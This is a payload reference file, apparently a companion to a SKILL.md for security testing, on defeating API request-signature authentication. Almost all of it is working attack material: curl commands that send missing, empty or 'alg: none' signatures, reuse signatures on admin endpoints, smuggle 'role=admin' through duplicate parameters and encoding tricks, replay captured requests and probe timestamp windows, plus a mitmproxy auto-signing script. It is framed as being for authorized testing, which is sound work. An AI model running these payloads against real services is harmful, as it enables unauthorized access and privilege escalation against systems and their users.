# API Auth Signing Bypass — Payloads

> Companion to `SKILL.md`. Signature generation snippets, bypass payloads, and replay patterns.
> All payloads are for authorized testing only.

## 1. Signature Generation Reference

### 1.1 MD5 + RSA

```python
import hashlib, json, time, uuid
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding

KEY = serialization.load_pem_private_key(open("private.pem", "rb").read(), password=None)

def sign_md5_rsa(app_key: str, body: dict) -> dict:
    ts = str(int(time.time()))
    nonce = uuid.uuid4().hex
    canonical = json.dumps(body, sort_keys=True, separators=(",", ":"))
    raw = f"{app_key}{ts}{nonce}{canonical}".encode()
    digest = hashlib.md5(raw).digest()
    sig = KEY.sign(digest, padding.PKCS1v15(), hashes.SHA256())
    return {"appKey": app_key, "timestamp": ts, "nonce": nonce, "sign": sig.hex()}
```

### 1.2 HMAC-SHA256

```python
import hmac, hashlib, json, time, uuid

def sign_hmac(secret: str, body: dict) -> dict:
    ts = str(int(time.time()))
    nonce = uuid.uuid4().hex
    canonical = json.dumps(body, sort_keys=True, separators=(",", ":"))
    raw = f"{ts}{nonce}{canonical}".encode()
    sig = hmac.new(secret.encode(), raw, hashlib.sha256).hexdigest()
    return {"timestamp": ts, "nonce": nonce, "sign": sig}
```

### 1.3 Sorted Query Canonicalization

```python
from urllib.parse import urlencode, quote

def canonical_query(params: dict) -> str:
    return urlencode(sorted(params.items()), quote_via=quote)
```

## 2. Bypass Payloads

### 2.1 Missing / Empty Signature

```bash
# Missing
curl -s -o /dev/null -w "%{http_code}\n" https://target/api/user -d '{}'
# Empty
curl -s -o /dev/null -w "%{http_code}\n" -H "sign: " https://target/api/user -d '{}'
# Null
curl -s -o /dev/null -w "%{http_code}\n" -H "sign: null" https://target/api/user -d '{}'
```

### 2.2 Algorithm Downgrade

```bash
curl -s -H "alg: none" -H "sign: x" https://target/api/user -d '{}'
curl -s -H "alg: HS256" -H "sign: x" https://target/api/user -d '{}'
```

### 2.3 Signature Reuse Across Endpoints

```bash
SIGN=$(sign_get_user)
curl -s -H "sign: $SIGN" https://target/api/user -d '{}'
curl -s -H "sign: $SIGN" https://target/api/admin/list -d '{}'
```

### 2.4 Duplicate Parameters

```bash
# Query
curl -s -H "sign: $(sign 'role=user')" "https://target/api/profile?role=user&role=admin"
# Body
curl -s -H "sign: $(sign '{"role":"user"}')" -d '{"role":"user","role":"admin"}' \
     -H "Content-Type: application/json" https://target/api/profile
```

### 2.5 Canonicalization Variations

```bash
# Case
curl -s -H "sign: $(sign '{"role":"user"}')" -d '{"Role":"admin"}' https://target/api/profile
# Encoding
curl -s -H "sign: $(sign 'role=user')" "https://target/api/profile?%72ole=admin"
# Whitespace
curl -s -H "sign: $(sign 'role=user')" "https://target/api/profile?role%20=admin"
# Array
curl -s -H "sign: $(sign '{"role":"user"}')" -d '{"role":["admin"]}' https://target/api/profile
```

## 3. Replay Payloads

### 3.1 Exact Replay

```bash
CAPTURE='appKey=...&timestamp=...&nonce=...&sign=...'
for i in 1 2 3; do
  curl -s -o /dev/null -w "%{http_code}\n" -H "sign: ..." -H "timestamp: ..." -H "nonce: ..." \
       -d '{"userId":"1001"}' https://target/api/account/list
done
```

### 3.2 Timestamp Skew

```bash
for skew in -86400 -3600 -300 -60 0 60 300 3600 86400; do
  ts=$(( $(date +%s) + skew ))
  curl -s -o /dev/null -w "$skew -> %{http_code}\n" \
       -H "timestamp: $ts" -H "nonce: $(uuidgen)" \
       -H "sign: $(sign_with_ts $ts)" -d '{"userId":"1001"}' \
       https://target/api/account/list
done
```

## 4. Token Refresh Patterns

### 4.1 Refresh Before Expiry

```python
def ensure_token(sess):
    if time.time() >= sess.expires_at - 2:
        sess.login()
```

### 4.2 Retry on 401 (Idempotent Only)

```python
def call(sess, path, body, method="GET"):
    r = sess.request(method, path, json=body)
    if r.status_code == 401 and method in ("GET", "HEAD"):
        sess.login()
        r = sess.request(method, path, json=body)
    return r
```

## 5. Signing Proxy (mitmproxy)

```python
import hashlib, time, uuid
class Signer:
    def request(self, flow):
        body = flow.request.get_text() or "{}"
        ts = str(int(time.time()))
        nonce = uuid.uuid4().hex
        raw = f"APP_KEY{ts}{nonce}{TOKEN}{body}"
        flow.request.headers["sign"] = hashlib.md5(raw.encode()).hexdigest()
        flow.request.headers["timestamp"] = ts
        flow.request.headers["nonce"] = nonce
        flow.request.headers["User-Token"] = TOKEN
```

## 6. Validation Checklist

- [ ] Signing client reproduces a known-good signature
- [ ] Token lifetime measured (observed, not advertised)
- [ ] Bypass matrix executed for every auth-related header
- [ ] Replay window measured
- [ ] Duplicate/canonicalization tests executed
- [ ] Evidence retained for every accepted bypass
